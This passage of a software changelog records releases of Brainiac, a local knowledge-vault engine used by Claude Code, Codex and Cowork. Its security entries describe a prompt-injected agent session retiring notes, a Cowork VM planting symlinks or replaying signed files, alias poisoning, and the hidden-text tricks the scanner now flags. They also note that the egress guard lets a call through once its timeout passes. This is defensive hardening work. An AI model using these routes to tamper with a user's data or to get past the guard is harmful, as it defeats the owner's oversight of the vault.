- **Autonomous care and self-recovery.** Scheduled update checks now distinguish network or registry outages from an up-to-date install without losing a previously known available version or burning install retries. An independent stopped-job monitor (`brainiac-care-check.py`) detects enrolled schedules that miss two awake hours across macOS, Linux, and Windows, and hands off repairs safely while preserving user pauses, schedules, and uninstalls — rolling back automatically if the first repaired run fails.
- **Recoverable first backups and owner spending limits.** Backup enrollment verifies the first encrypted archive is recoverable, and `spend_limit` enforces the owner's configured spending cap before paid background synthesis runs.
- **Verified dependency updates and TUF release policy.** Engine updates verify a signed embedded dependency manifest (`dependency-manifest.json`), stage a replacement environment before an atomic swap with rollback, keep private pilot feeds separate from public updates, and support post-activation withdrawal and rollback.
- **Calm, deduplicated alerts and local 30-day care reporting.** `brain alerts` suppresses transient noise, emits one actionable notice per repeated incident, and clears on recovery without leaking private paths. `brain health-report --days 30` reports count-only interruption and recovery metrics locally with zero private strings.

### Changed
- **Unified assistant health and update guidance.** Claude Code, Codex, and Cowork `brainiac-health` and `brainiac-update` skills now share the same classification rules; optional plugins no longer degrade a healthy vault verdict.

### Fixed
- Scheduled-hook staleness checks now inspect only vaults maintained by a registered job.
- Engine snapshot copies skip transient Python bytecode temp files renamed away by a running engine.
- `brain doctor` states plainly when running Desktop servers need no restart.
- The egress guard's arithmetic hint names `((n++))` instead of a broken command when refusing `$((...))`.

## [0.25.8] — 2026-12-19
### Added
- Automatic corrupt-index self-repair with activation journaling and 23-case recovery matrix verification.
- Decision-layer source retention, snapshot drift withholding, and fail-closed inbox answer durability (`sec-04`).
- `tokenizers>=0.15,<1.0` compatibility pin so unconstrained installs stay on ONNX-compatible tokenizers.

### Fixed
- Reconciled stabilization fixes with `0.25.7` F1–F7 symlink-safe staging and session-memory protections (`233/233` reconciled tests green, `0` static-gate violations).
- Cross-platform verification across macOS (`launchd` + laptop sleep), Linux (`systemd --user` + OS reboot), and Windows (Task Scheduler + non-admin, battery, sleep, reboot).

## [0.25.7] — 2026-12-18
### Fixed
- The Cowork installer no longer follows links that the Cowork VM plants in the staging folder.
  Every write into `.brain/` goes through one writer that refuses a linked folder and replaces a linked file.
  A linked staging folder now stops the install with `[install] REFUSED`.
- The installer's Python calls no longer import code from the folder you run the installer in.
- `brain init` writes the Cowork prompt without following a planted link, and reads the trusted repository manifest.
- The host no longer follows planted links at the session memory files, the brief, digest and health pages,
  and the engine feedback notes. This covers the session-start and pre-compact hooks and the retrieval watch.
  A link or FIFO at the handoff now gives one "SESSION MEMORY REFUSED" line instead of its text.

## [0.25.6] — 2026-12-18
### Fixed
- Type checks in the public repository pass again. The 0.25.5 link fix used two typing forms that the checker rejects. Behavior is unchanged.

## [0.25.5] — 2026-12-18
### Fixed
- The command guard now explains how to rewrite a command that uses `$(...)` or backticks.
  It still refuses these commands. The message names the inner command to run first.
- The host no longer follows links that the Cowork VM plants in the vault folder.
  This covers the staged VM binary check, the owner inbox, the model worker start and the vault id file.

## [0.25.4] — 2026-12-17
### Fixed
- Older or independently installed skill bundles no longer block Cowork updates.
  Brainiac checks every skill it manages and leaves other bundles in place.

## [0.25.3] — 2026-12-17
### Changed
- Scheduled updates verify each required Cowork program and skill bundle against a signed file list.
  The host can download the package without a source checkout and repair damaged files from a verified local copy.
- The updater keeps the previous engine and workspace programs until the final checks pass.
  After an interruption, the next scheduled run restores unfinished changes.
  The first upgrade from an older updater still uses its existing engine recovery rules.

## [0.25.2] — 2026-12-16
### Fixed
- The updater now syncs each Cowork destination once, even if the Mac changed its name. Separate snapshot destinations still get separate syncs.
- Existing warnings about quarantined files and an idle query log stay visible in the health report. They no longer cause a successful update to report failure.

## [0.25.1] — 2026-12-16
### Changed
- Installed wheels check PyPI even when a local development checkout has a different version.
  Only host files used for packaging and workspace updates affect the checkout safety check.
- The improve skill shares review outcomes across checkouts. The packaged instructions now explain the goal of automatic maintenance.
- Existing host connections can use the updated engine on the next call. Older connections need one restart for this change.
- The hourly check recognizes Mac jobs after a vault move and verifies existing user plugin updates on disk.
  Failed component updates can retry without a second engine installation.

## [0.25.0] — 2026-12-16
### Changed
- The 13 kernel and extras skills load their guides from the installed engine in Cowork and Claude Code.
  Existing users update the plugins once and restart Claude Desktop once.
  Guide changes then follow engine updates. New skills, changed descriptions and changed pointers still need a plugin update.
- Desktop checks now report incompatible pointers. Version labels and description changes alone need no action.
- The packager now sets and checks the marketplace version in the repository with each release.

### Fixed
- If PyPI does not list a release yet, the hourly update waits quietly and checks again on the next run.
  A successful update clears the hold. Unchanged scheduled jobs need no manual refresh.

## [0.24.0] — 2026-12-16
### Added
- **Install-and-forget setup across macOS, Linux, and Windows.** Added systemd user-timer setup for Linux (`scripts/install-brief-linux.sh`), resumable setup after interruption, per-task Windows run logs, and verified first scheduled runs and missed-run catch-up across platforms.
- **Fault classification and calm attention reporting.** Damaged index files, disk-full errors, and missing models are classified without mutating damaged files, surfaced once in `brain alerts` and the exceptions page with one safe next step, and never publish broken snapshots over a working Cowork copy.
- **Safe updates with automatic rollback.** Engine updates verify the installed version, probe search and retrieval before switching, preserve scheduled jobs across macOS/Linux/Windows, and roll back cleanly to the last working version if verification fails.
- **Scheduled backups with verified restore proofs.** Automatic backup folds stream encrypted archives without deleting existing originals, run periodic restore proofs in isolation, refuse to overwrite live data on restore, and keep key files out of every archive.
- **Stronger recall, decision support, and review relevance.** Improved bilingual lookup, named-entity ranking, superseded-decision history, cross-project connection retrieval, and decision-review filtering so genuine proposals lead without noisy routine reviews.
- **Local first-month health report (`brain health-report --days 30`).** Summarizes expected runs, successful background work, verified repairs, interventions, unresolved faults, alert usefulness, and missed critical faults from local count-only logs with zero note content or identifiers.
- **Release-outcome gates and rehearsal tooling.** Added `tools/check_product_outcomes.py`, `tools/rehearse_second_brain.py`, `tools/windows_check.py`, and `docs/acceptance/second-brain-release.md` so release candidates verify installed-package recall, platform receipts, and tester-kit readiness.

### Fixed
- **Rebuilding an index no longer downgrades a note's declared classification.** `brain rebuild` preserves declared labels and refuses unreadable or drifted label blocks rather than silently lowering them.
- **Updating `pip --user` and editable engine channels refreshes scheduled jobs cleanly.** `refresh_jobs` no longer builds an invalid Python path when an install channel has no dedicated virtualenv directory.

### Security
- **`filelock` 4.2.10 → 4.3.2 in the dependency lock.** `pip-audit` reported known vulnerabilities in 4.2.10, a dependency of `huggingface-hub`.
- **The search-model library no longer sends usage data.** `onnxruntime` 1.31.1 sends usage data to Microsoft by default and stores a device ID on the machine. Brainiac now sets the library's off switch (`ORT_DISABLE_TELEMETRY=1`) before it loads the library. Set `ORT_DISABLE_TELEMETRY=0` yourself to allow it.

## [0.23.2] — 2026-12-10
### Fixed
- **A file write that only mentions the egress guard's folder is no longer refused.** The guard refused any `Write` or `Edit` whose content named its own folder, so a note or ledger that quoted the refusal message could not be saved. File writes now match only their target path; a write TO the engine pin, registry or session folder is still refused, and shell commands keep the full-text match.
- **The guard checks the resolved path of a file write.** A write to the engine pin through `~/...` or a path relative to the hook's folder is now refused like the plain path.

## [0.23.1] — 2026-12-06
### Fixed
- **Writing a note works on Windows again.** Every note write died with `module 'os' has no attribute 'fchmod'` on Windows, because the atomic write called `os.fchmod` for a 0o644 file. Earlier releases had the same fault. The new key store smoke job on Windows found it. The call is now skipped where the OS has no `fchmod`.

## [0.23.0] — 2026-12-06
### Added
- **The audit signing key and the backup encryption key live in an owner-only key file, on every operating system (ADR-0017, SPEC R20).** Before, Brainiac read both keys from the macOS Keychain or the Windows Credential Manager, and Linux had no store. Now `<app-data folder>/keys/` holds `audit-signing-key.pem` and `encryption-key.b64` with owner-only permissions. A key already in the OS store is imported once, and `brain doctor` reports key custody. Managed mode reads the file and still ignores the environment and the key command. The environment and key-command sources keep working.
- **Key files stay out of every copy that leaves the host.** The export, the backup, the restore and the Cowork staging refuse a key file, a link to one, and a folder that holds one. The engine records each key folder it uses, and the uninstall skill keeps `~/.brainiac` while the workspace registry has entries.

### Fixed
- **The uninstall cleanup had an inverted exit code.** It removed `~/.brainiac` when workspace entries remained and kept it when the list was empty.
- **A blank `BRAIN_AUDIT_KEY_PEM` plist entry no longer counts as a key, and one unreadable workspace registry no longer aborts a re-stage.** No writer saves over a registry it cannot parse. The restore name-clash check reads member names as `/` paths on every host.
- **No search-latency warning under a 100 ms daily median.** A 51-note vault times its self-test at about 10 ms, so a busy Mac raised `trend:selftest_ms` on 9 of 30 days. The percentage is now not reported under 100 ms.
- **The monthly retrieval watch waits 180 s for the reranker.** One slow query passed the 30 s default and the run ended with no result. A value already in the environment still wins.

### Known limits
- A copy or a hard link of a key file under another name is not detected by the export, backup and Cowork checks. A model folder changed between the check and the copy is not caught. Windows and a real Keychain import were not run in this release.

## [0.22.4] — 2026-12-04
### Fixed
- **Answered cross-tier pairs no longer warn.** The corpus-invariants watchdog counted every pair, so `brain doctor` and the weekly summary kept reporting pairs the owner had answered "not a duplicate". Those pairs now leave the counts and are reported as "answered". An answered raise that is still cross-tier, and any pair with a missing label, stay counted.
- **Two engine updates can no longer run at once.** A manual `brain update` (a release deploy runs one) took no lock, so it could install while the hourly auto-update installed, and the engine ended up mixed and unable to import. Every update now takes `~/.brainiac/update.lock`: a manual one waits up to 30 minutes, the hourly one defers.

## [0.22.3] — 2026-12-03
### Fixed
- **A `brain-mcp` server no longer grows to about 4 GB.** Its first search loaded the embedder and the reranker into the server, which lives as long as the Claude desktop app, and macOS never gave that memory back (398 MB to 4,205 MB in one call). The models now run in a child process that exits after `BRAIN_WARM_ENGINE_IDLE_S` (default 120) idle seconds; the server stays at 100-180 MB. The first search after an idle period loads the models again. The CLI and the warm engine are unchanged.

## [0.22.2] — 2026-12-01
### Changed
- **The engine's code is split into subpackages (ADR-0016).** `src/brain/` held 215 flat modules; the moved ones now live in subpackages, and the 12 old import paths that callers use keep working through the frozen shims in ADR-0016 §4. Command behaviour is unchanged. A test that patches an engine name must patch it in the module that now reads it.

### Fixed
- **The monthly graph build takes minutes, not hours.** `brain graphify` asked the vector store for neighbours once per note and rebuilt the whole link graph for every candidate pair. It now ranks neighbours in memory from each note's mean vector. On an 8,059-note vault a build went from 2.6 h to 95-109 s and 0.8 GB of memory (3 runs). Candidates are now the exact nearest notes, so some inferred links differ from the previous build.
- **A running `brain maintain` keeps its lock.** The 2-hour stale-lock timer no longer breaks a lock whose holder is still alive on this host (cap 24 h), so a second run no longer starts beside a live one.

## [0.22.1] — 2026-11-29
### Fixed
- **The outbound guard no longer refuses tool calls because the machine is busy.** Under load a healthy `brain check-egress` passed the guard's 3 s limit, and the guard refused the call as a timeout. The check now has 10 s and the whole guard 12 s. New installs register the hook with a 15 s timeout, and `brain update` / `brain install-hook` raise an existing lower (or non-numeric) timeout on the guard's own entry to 15 s, because Claude Code lets a call through once a hook passes its timeout. `brain doctor` reports a guard entry whose timeout is still below 15 s (`manual-required` on a harness-managed `~/.claude`).

## [0.22.0] — 2026-11-28
### Added
- **Repeated searches answer in about half a second without the second ranking (rerank).** The first read command (`search`, `get`, `recent`, `grep`, `dossier` and the other read verbs) starts a resident engine that keeps the models loaded; the next commands use it. Measured on a real vault: a search without rerank went from 2.45 s to 0.56 s, with rerank from 9.76 s to 5.04 s. The output is byte-identical and the classification filter still applies. The engine holds about 2.8 GB once the reranker loads and stops after 120 idle seconds (`$BRAIN_WARM_ENGINE_IDLE_S`); `BRAIN_WARM_ENGINE=0` turns it off. Changed code on disk, a different `BRAIN_` environment, `--role vm` or Windows run the command in-process as before.

### Removed
- **Completed Chief-of-Staff extraction (`0.22.0`, ADR-0015 Step 5).** Stripped all extracted `src/brain/cos/`, legacy `_optional.cos_available()` fallbacks, COS core mixins, and the 17 top-level `cos`/`cos-*` CLI verbs (`VM_ALLOWED` 23 → 22), while retaining allowlisted `brain.host_hooks` (`HostHookProvider`) dispatch for companion plugins (`brainiac-cos`).

### Fixed
- **A crashing attachment parser no longer stops the ingest run.** Each attachment is parsed in a child process. A crash quarantines that one file as `parser_crashed`, a hang past `$BRAIN_PARSE_TIMEOUT_S` (900 s) as `parser_timeout`, and the run goes on. The child runs as the same account: it contains crashes and hangs, not a parser exploit. It adds about 0.5 to 2 s per file; `BRAIN_PARSE_ISOLATION=0` parses in-process.
- **Images are decoded only as PNG, JPEG, WEBP, GIF, BMP or TIFF.** A file with another image format inside is quarantined as `image_open_error` instead of reaching one of Pillow's rarely used decoders.
- **A slow search returns results instead of timing out.** The desktop app cuts every tool call at 60 s, and a multi-language search under machine load ran past that, so the caller got "Request timed out" and no results. `search` (CLI and broker) now has a 50 s deadline (`$BRAIN_SEARCH_DEADLINE_S`, `0` turns it off). Past it, the search skips the re-order passes it has not started, waits for a running pass only until the deadline, and stops waiting for a model slot. It then returns the order it has, with a `deadline` block in the JSON output. Maintenance and eval searches keep the old behaviour. For the CLI the deadline starts after start-up, so process start and model load do not count.
- **Upgrading over an older COS-bearing install no longer leaves a stale `brain.cos` namespace package (`pip#11835`).** `refresh_engine_channel` now prunes orphan `site-packages/brain/cos/__pycache__/` directories on upgrade, and `brain doctor` flags any leftover orphan directory as stale with `/brainiac-update` remediation.

## [0.21.0] — 2026-11-27
### Added
- **Public host-extension APIs and allowlisted `brainiac.host_hooks` seam (`0.21.0`).** Exposed `brain.lock.{open_lock_fd,try_lock,unlock,advisory_file_lock}`, `brain.atomic_temp.write_bytes_durable`, `brain.config.app_data_base`, `BrainCore.{read_inbox,write_inbox,require_host,append_hot_entry}`, generic non-core overlay validation, and the host-only allowlisted `brain.host_hooks` (`HostHookProvider` + `load_host_hooks`) extension seam.

## [0.20.58] — 2026-11-23
### Fixed
- **A write to the session's own scratchpad no longer starts the engine.** The egress guard checked an Edit or Write to Claude Code's private temp folder (`/tmp/claude-<uid>/…`) for restricted terms, which cost one engine start (about 0.5 s) per write. A file there cannot leave the machine, so the guard now allows it at once. It skips the check only for a folder the current user owns: `/tmp` is shared, and a folder another user made is still checked. A symlink or a `..` path out of the scratchpad, a sibling folder and plain `/tmp` are still checked.

## [0.20.57] — 2026-11-23
### Fixed
- **`brain doctor` finds the egress guard in the global Claude Code settings.** The guard row read only the project's `.claude/settings.local.json`, so a host that registers the guard once in `~/.claude/settings.json` showed a false `warn`, and the only way to clear it was a second registration that ran the guard twice on every tool call. The row now also reads the global file, including an entry that a deploy tool wraps in its fixed timing wrapper. Only the exact wrapper text counts: a wrapper with an early `exit` or an `|| true` still reads as not registered. The installer keeps its strict rule.
- **The egress guard starts fewer processes on each tool call.** It reads its input and splits paths with shell builtins, so a `Read` call no longer starts eight processes. The decisions are the same. The script header now also says that Claude Code refuses a call whose guard does not finish in time.

## [0.20.56] — 2026-11-21
### Fixed
- **The linking-lane health check no longer reports a working lane as stalled.** The weekly linking lane runs once a week, but its health check counted only sources linked *today*, a count that resets at midnight. So it failed six days in seven, and after two such weeks `invariant:unlinked_sources` raised "linking lane unhealthy" while the lane was linking 64 to 80 sources each Sunday. The lane's worklist now keeps `last_consumed_on`, the last day a source left it, and the check passes while that day is at most 8 days old. A lane that links nothing for more than 8 days still fails.

## [0.20.55] — 2026-11-21
### Fixed
- **`brain check-egress` starts about 40% faster, so the Claude Code egress guard no longer times out on a loaded machine.** The guard runs this verb on every tool call. The CLI loaded the whole engine core at start-up, and one parser loaded it for a help-text constant, though `check-egress` never uses it. The core now loads only for verbs that need it. Measured in one shell at load 31: median about 300 ms before, about 186 ms after.

## [0.20.54] — 2026-11-19
### Fixed
- **The public `semgrep` check is green again.** It failed on every release since 0.20.50 on one false finding: the `brain` launcher shim is written with mode `0o755` because it must be executable. The line now carries a reviewed inline suppression with the reason.

### Added
- **Text views tag our own earlier proposals, and the agent rule says what the mark means.** `search`, `grep`, `bases-query` and `dossier` print `[own output]` on a row that already carries `own_output: true`; nothing else in the text changes. `AGENTS.md` section 5 (and its two copies) and the MCP tool descriptions now say: never cite an `own_output` row as evidence for a claim, because the mark shows who produced a note and never raises trust. No version bump: ADR-0004 ranks "docs, prompt/skill wording that changes no contract" as PATCH, and this release is not cut here.

### Security
- **A dropped `.supersedes` sidecar or `replaces:` no longer retires a note by
  itself (F12/F14).** The drop folder is on the mount the VM can write, so either
  file could retire any vault note with no owner step. The declaration is now
  staged as a default-reject owner question and applies only after the owner
  accepts it, and a standing accept-all never answers a batch that holds one.
  The drop lane may only name a note a Cowork VM may read (`Internal` at most,
  lower if the signed VM ceiling is lower); any other id is refused like an
  unknown one and counted under `supersede_declared_failed`. That includes a
  drop-lane deliverable admitted at the default `MNPI`: retire it with
  `brain supersede` on the host. The version-link proposals, ledger and run log
  moved off the mount to a host-private `cos-version-links/<vault slug8>/`
  folder, with no carry-forward: old files are left in place, ignored, and
  counted as `legacy_mount_store_ignored` in the version-link fold report. Also
  fixed: an accepted broker-declared pair always failed its hash check (empty
  hashes).
- **The commitment spine's event store lives off the Cowork mount.** It sat at
  `<vault>/.brain/cos/host/commitments.sqlite`, inside the workspace the VM writes,
  so a `created` or `cancelled` event the VM planted there was reduced and
  re-rendered into the radar and `shared/spine-summary.md` as the host's own record.
  It now lives under the host-private base (`cos-spine/<vault_slug8>/commitments.sqlite`,
  with the same app-data fallback as the graduation store). **What changes for you:**
  the spine starts empty after the upgrade. The old file is never read, imported or
  deleted, because importing it would take in whatever a VM could have planted;
  re-enter any commitment you still trust with `brain cos-spine record`.
  **Not covered:** events are not signed, so a process running with your own
  permissions on the host can still write the store (the A-14 posture), and
  `host/corrections.sqlite` stays on the mount.
- **Older signed copies of the alerts feed and `exceptions.json` are refused on
  the host; an untrusted note still guards its title.** Both files sit on the
  mount the VM can write, and the signature covers only the file's own fields, so
  a VM could copy an older signed file back over the new one. Each file now signs
  a full UTC `generated_at`; the host records the newest one it wrote in a private
  file off the mount and refuses a file that is older, or has none once a record
  exists. With no record yet (the first run after upgrading) it accepts, as before.
  The VM cannot read that record: its check keeps the existing two-day window on
  the signed `generated_at` (older summaries without the full stamp pass within it).
  Separately, the generated egress ring now keeps the TITLE of a note stamped
  `provenance.trust: untrusted` (owner ruling 2026-11-18); only its `aliases`, the
  poisoning vector, are skipped, counted in `regenerate()["untrusted_aliases_skipped"]`.
  An untrusted title never replaces or raises a trusted note's claim on the same
  term, and when the ring is over its row cap every untrusted row is cut (lowest
  tier first) before any trusted one (`regenerate()["untrusted_rows_cut"]`). The
  host replay check also keeps the older rule as a second check: a feed or summary
  dated before the newest `last_run` in the private maintain state is refused even
  with no freshness record; if that record cannot be written the feed carries the
  finding `maintain:freshness-record-unwritten`.
- **`brain restore-index` only installs a snapshot this host signed.** The
  snapshot folder can sit on the Cowork mount, which the VM can write, and the
  manifest's `sha256` was never checked: a VM that swapped the snapshot database
  could have made it the live index. `brain snapshot` now signs the manifest with
  the host audit key (new `signature` field). `restore-index` refuses a snapshot
  whose manifest is missing, unsigned, signed by another key or altered, or whose
  database does not match the signed `sha256`. It checks the file before opening
  it and checks again on a private copy that is then moved into place.
  `brain snapshot` also builds, hashes and signs the database in a private file
  beside the live index (`<index>.snapshot-stage`) and only then copies it into the
  snapshot folder, so a write to that folder during a publish can no longer get its
  bytes signed. The published file is still owner-only (0600).
  **What changes for you:** a snapshot published by an older engine is unsigned and
  `restore-index` refuses it until the next `brain snapshot` (the hourly run does
  this); if no audit key can be read, `brain snapshot` still publishes, unsigned,
  and logs one warning, and that publish replaces a signed snapshot with an unsigned
  one on purpose. An older engine on the VM reads a signed manifest as "no
  snapshot" until it is updated. **Not covered:** the VM's own `--role vm` read of
  the snapshot (it holds only a key on the same writable mount; see A-13), and
  replay of an older snapshot the host did sign.
- **A note that only cites another note no longer lets a broker session retire
  it (F32).** The broker's `supersede` applied a pair when any trusted note had
  `[[old-id]]` anywhere in its body, so a prompt-injected session could retire
  every note a trusted note cites. A body link no longer relates a pair; a
  trusted successor declaring `replaces:` (or `previous_version`), or a shared
  document name, still does. **What changes for you:** a pair related only by a
  prose link is now staged as the usual default-reject owner question
  (`{applied: false, proposed: true}`) instead of applied; to apply one at once,
  add `replaces: <old-id>` to the new note's frontmatter or run `brain supersede`
  on the host. The same check re-runs when you accept an engine-deduced version
  proposal, so one that only a body link supported now declines with "the vault
  no longer relates these notes". **Not covered:** a note dropped into
  `inbox/_deliverables/` is not stamped untrusted, so its `replaces:` still
  relates a pair.

### Changed
- **`supersede` answers `already_done: true` on an identical repeat.** When an agent repeats a supersede that already went through (for example after a timed-out call), the engine returns success with `already_done: true` and writes nothing; a repeat naming a different newer note is still refused. With reindex on, it re-syncs the index, so a crash between the journal clear and the sync heals. The broker `supersede` passes the key through. No version bump.
- **39 tuning settings are now plain constants.** Nothing in the repo, the live launch agents or any workflow set them, so behaviour is unchanged; setting one in the environment no longer does anything. Removed environment names: `BRAIN_COS_GC_DAYS`, `BRAIN_COS_KEEPER_HORIZON_DAYS`, `BRAIN_COS_SWEEP_RECENCY_SECONDS`, `BRAIN_GOLDEN_RETRY_BASE_MINUTES`, `BRAIN_GRAPH_ORPHAN_GROWTH_MAX`, `BRAIN_ORPHAN_SUSTAINED_GROWTH`, `BRAIN_GRAPHIFY_DRIFT_PCT`, `BRAIN_GRAPHIFY_COOLDOWN_DAYS`, `BRAIN_HEALTH_HISTORY_MAX_BYTES`, `BRAIN_HEALTH_HISTORY_READ_WINDOW_DAYS`, `BRAIN_HEALTH_ARCHIVE_RETENTION_DAYS`, `BRAIN_HEALTH_LATENCY_REGRESSION_PCT`, `BRAIN_HEALTH_QUARANTINE_REGRESSION_PCT`, `BRAIN_HEALTH_GOLDEN_REGRESSION_PCT`, `BRAIN_HEALTH_REMEDIATION_COST_REGRESSION_MULTIPLE`, `BRAIN_REMEDIATION_COST_ALERT_USD`, `BRAIN_NOTIFY_MARKER_RETENTION_DAYS`, `BRAIN_OFFHOST_DAILY_STALE_HOURS`, `BRAIN_LANGUAGE_MIN_SHARE`, `BRAIN_LANGUAGE_MAX`, `BRAIN_INTEGRITY_BOILERPLATE_PATTERNS`, `BRAIN_MULTI_MAX_VARIANTS`, `BRAIN_EMBED_MAX_TOKENS`, `BRAIN_RERANK_MAX_TOKENS`, `BRAIN_WHOLENOTE_MAX_CHARS`, `BRAIN_RERANK_TOP`, `BRAIN_RERANK_MAX`, `BRAIN_RECENCY_HALFLIFE_DAYS`, `BRAIN_RERANKER_MODEL`, `BRAIN_MOUNT_SCAN_WORKERS`, `BRAIN_VERSIONLINK_MIN_SIMILARITY`, `BRAIN_VERSIONLINK_WINDOW_DAYS`, `BRAIN_COS_MIN_COVERAGE`, `BRAIN_COS_SHEET_CHAT_MODEL`, `BRAIN_COS_SHEET_CHAT_TURN_SECONDS`, `BRAIN_COS_SHEET_GATE_SECONDS`, `COS_SIGNIN_MAX_AGE_HOURS`, `BRAIN_SYNTHESIS_LINK_BUDGET`, `BRAIN_SYNTHESIS_MAX_TURNS`. Deployment settings (paths, keys, model folders) stay and are listed in `docs/operations/deployment-settings.md`.

## [0.20.53] — 2026-11-14
### Security
- **A symlinked note can no longer make the vault scan read a file outside the
  vault (2026-11-14).** The scan followed a `.md` symlink, so the search index
  and `brain project` could take in text from any file the link pointed at.
  Each note is now opened once. The scan refuses a file that is not a regular
  file, a file whose real path is outside the vault, and a file inside an
  excluded folder. It also stops if the vault folder itself is swapped during
  a scan, so a sync cannot delete index rows. Every refusal is counted as
  `excluded_unsafe_note` in `sync`, `rebuild` and `brain project`.
### Fixed
- **The hourly draft drain refuses a draft over 64 MiB.** Before, one huge
  file from the Cowork VM was read whole into memory.
### Removed
- Five old scripts that nothing called.

## [0.20.52] — 2026-11-14
### Fixed
- **Two kinds of unreadable file now read themselves on the nightly retry
  (2026-11-14).** A PDF from "Microsoft Print to PDF" draws its text as
  shapes, with no font and no image, so the PDF reader's OCR found nothing.
  A Word file made of pasted slide pictures has no text at all for the Word
  reader. Both sat in quarantine and became an owner question after three
  nights. The retry step now drops an image-only PDF instead of the same
  bytes, and the PDF reader's own OCR reads it. On the three real files: 746,
  1,434 and 1,714 words, no hidden-text flags. Page rendering uses the
  optional `pdftoppm` (poppler); without it the retry copies the file as
  before.
- **Search does less wasted work**, and the rerank window and the tier list
  each have one value in the code instead of several copies.
- **Two checks that never ran now run**, and tests that could not fail are
  fixed or removed with the dead code they guarded.
- **The release deploy step packages the marketplace checkout too**, so the
  closing health check no longer fails on a stale version marker, and the
  Cowork VM build fetches its Debian packages over HTTPS.
### Changed
- Dependency lock files refreshed to current safe versions.
- The two nightly page scripts are split into parts; the page they produce
  is unchanged.
- Agent instructions and skills state current rules in the present tense
  and no longer name files or tools that do not exist.

## [0.20.51] — 2026-11-12
### Security
- **Two more ways to hide text are flagged (VULN-3418 retest, 2026-11-12).**
  `font-size:0` with no unit, and the `color` attribute of `<font>`
  (`<font color="#ffffff">`, `"white"`, or a bare `ffffff`), walked past the
  HTML, email and Markdown scans. A bare number now counts as pixels, and
  `<font color>` and `bgcolor` set the text colour and its ground below any
  CSS. On 184 real HTML and email originals: no change in findings.
- **The rest of that family is flagged too (2026-11-12 review).** CSS
  colour names beyond `white`/`black` (`snow`, `ivory`, `whitesmoke`, …),
  hex with transparency (`#fff0`, `#ffffff80`), the size units `%`, `vw`,
  `vh`, `ex` and `ch`, a box squeezed to 1px or less with its overflow
  hidden, `transform:scale(0)` and Outlook's `mso-hide:all`. The Markdown
  scan now runs the HTML scan on any HTML inside a note, so off-page,
  dark-on-dark and `hidden` text is caught there as well. On 8,746 vault
  notes and 184 HTML and email originals: no verdict changed.

### Fixed
- **A mailbox read answered 503 is sent once more.** The nightly's settle
  step stopped on one `http 503` from Outlook (12 Nov: 9 of 37 changes not
  dispatched). A read is now retried once after 2 s; a write is never
  re-sent.

## [0.20.50] — 2026-11-12
### Security
- **The host no longer trusts files the Cowork VM can write (scan of
  2026-11-11, 59 of 61 findings).** Every host job that reads or writes the
  shared mount now refuses a planted symlink instead of following it: the
  ingest claim, quarantine and duplicate folders, the extract-retry copy, COS
  pending/claim/quarantine readers, run-record migration, the e-check report,
  the corrections store, Cowork staging, the provisioning result file, PARA
  moves and sign-repair.
- **Forged records are refused.** An owner answer is acted on only when the
  host's own answer ledger confirms it (unconfirmed ones are named in the
  consume report); sheet marks must match the host-written sheet;
  version-link proposals need a host staging record and a recomputed digest;
  `exceptions.json` is verified against the host's key on the host too, so
  `brain alerts` now reads the key once (~1 s); version stamps must match a
  strict pattern before they reach the session banner.
- **Frontmatter:** YAML anchors and aliases are refused, every duplicate of a
  stamped key is rewritten, and an untrusted note is re-parsed after stamping.
  Keys must match `[A-Za-z0-9_.-]+`. A drafted update needs a chain that covers
  the current bytes; untrusted or draft notes no longer join version families.
- **Weekly synthesis** runs only the engine's own retro script, and the model
  may edit only `hot.md`, `handoff.md` and `lessons.md` (never `inbox.jsonl`).
- **The unattended update installs the attested file by URL and sha256**, not
  just by version.
- **Bounded parsing:** five regexes a hostile document could stall now run in
  linear time; `grep` has a 20 s whole-call budget; the Cowork leak scanner
  runs untrusted databases read-only under a deadline and reports a timeout as
  a leak; run reports over 1 MB score INCONCLUSIVE.
- Interview notes stay inside `brain/` and cannot add frontmatter lines; the
  generated keyword ring strips HTML comment markers; reply drafts in an HTML
  body are encoded; provisioning re-checks the vault path after the claim.

### Fixed
- The weekly synthesis turn cap is 320, not 120.
- A busy writer lock is a deferred publish, and the synthesis outcome is one
  word from a closed list.
- A file named like a different attachment is skipped, not a stopped night.
- The plan binding keeps every pass of a run, not only the last.
- A weekday night of only trusted archives still builds its sheet; text
  holding `{{` no longer refuses the sheet.
- An auto-PARA-archived deliverable anchor still counts as anchored; the
  hourly brief's skip check no longer matches another copy of itself.
- A sent reply is scored only if it came after the draft, and only once.

### Added
- Morning sheet: today's meetings with prep cards, one "Decide or reply" list
  (at most 5), "You owe", "Your projects overnight", "Your action list" with
  Done and Drop, and "Ready to archive". Trusted archive categories are checked
  on the Friday sheet only.
- The night reads the owner's Inbox > Action folder, read-only. Prep cards
  search the vault at Internal.

## [0.20.49] — 2026-11-04
### Security
- **An image that declares too many pixels is refused before it is decoded.**
  Pillow only raises at twice its own 89.5 M-pixel warning threshold, so a
  ~100 KB PNG could make ingest hold hundreds of MB. The image handler now
  quarantines such a file as `image_too_many_pixels`, and PowerPoint picture
  OCR skips it.
- **Backups are owner-only from the first byte.** The archive is created
  with mode 0600, and an existing one is tightened; the default umask left a
  plaintext copy of the whole vault readable by every local user.
- **The unattended update installs exactly the version it verified (A-03).**
  The nightly checked the attestation of one version, then ran a bare upgrade
  that installed whatever PyPI served at that moment. Every PyPI channel (uv
  tool, pipx, pip) now pins the verified version. `brain update` run by hand
  is unchanged.
- **The golden check no longer gives Codex the vault folder or a shell
  (public PR #36).** Codex calls one fixed host tool that runs the scorer,
  and its answer must equal the host's own measurement.
- **Bounded document work.** A PDF has a page cap and a 120 s wall-clock
  budget (an over-limit file is quarantined with the limit named, and OCR
  stops between images once the budget is spent). A workbook that declares a
  huge range is read at most 200 columns wide (a 4.8 KB file took 58 s, now
  0.7 s). Capture-inbox drafts are read without following symlinks, and a
  FIFO no longer hangs the remediation read.
- `pypdf` floor raised to 6.21.4. Accepted risks A-16 (Python 3.10 keeps
  Pillow 12.3.0 and filelock 4.1.0) and A-17 (a sandbox draft keeps the
  classification it declares) are recorded in `docs/security-acceptances.md`.

### Fixed
- A draft whose title contains `---` survives staging.
- State files are written atomically through one helper.
- Failures that were swallowed silently are now logged.
- A blank small screenshot is retried once on a high-contrast copy within the
  same time budget; recovered text is flagged for review (public PR #36).
- `brain doctor` reads the registry on a pipx install and follows a symlinked
  launcher to its install channel (public PR #36).

### Added
- `BRAIN_UPDATE_ENGINE_ONLY=1` updates the engine only, for a Codex-only host
  (public PR #36).

### Changed
- Internal simplification: shared dedup and atomic-write helpers, uncalled
  functions removed, complex functions split. No behaviour change intended.
- CI actions bumped to their current pinned releases (public PRs #37-#41).

## [0.20.48] — 2026-10-28
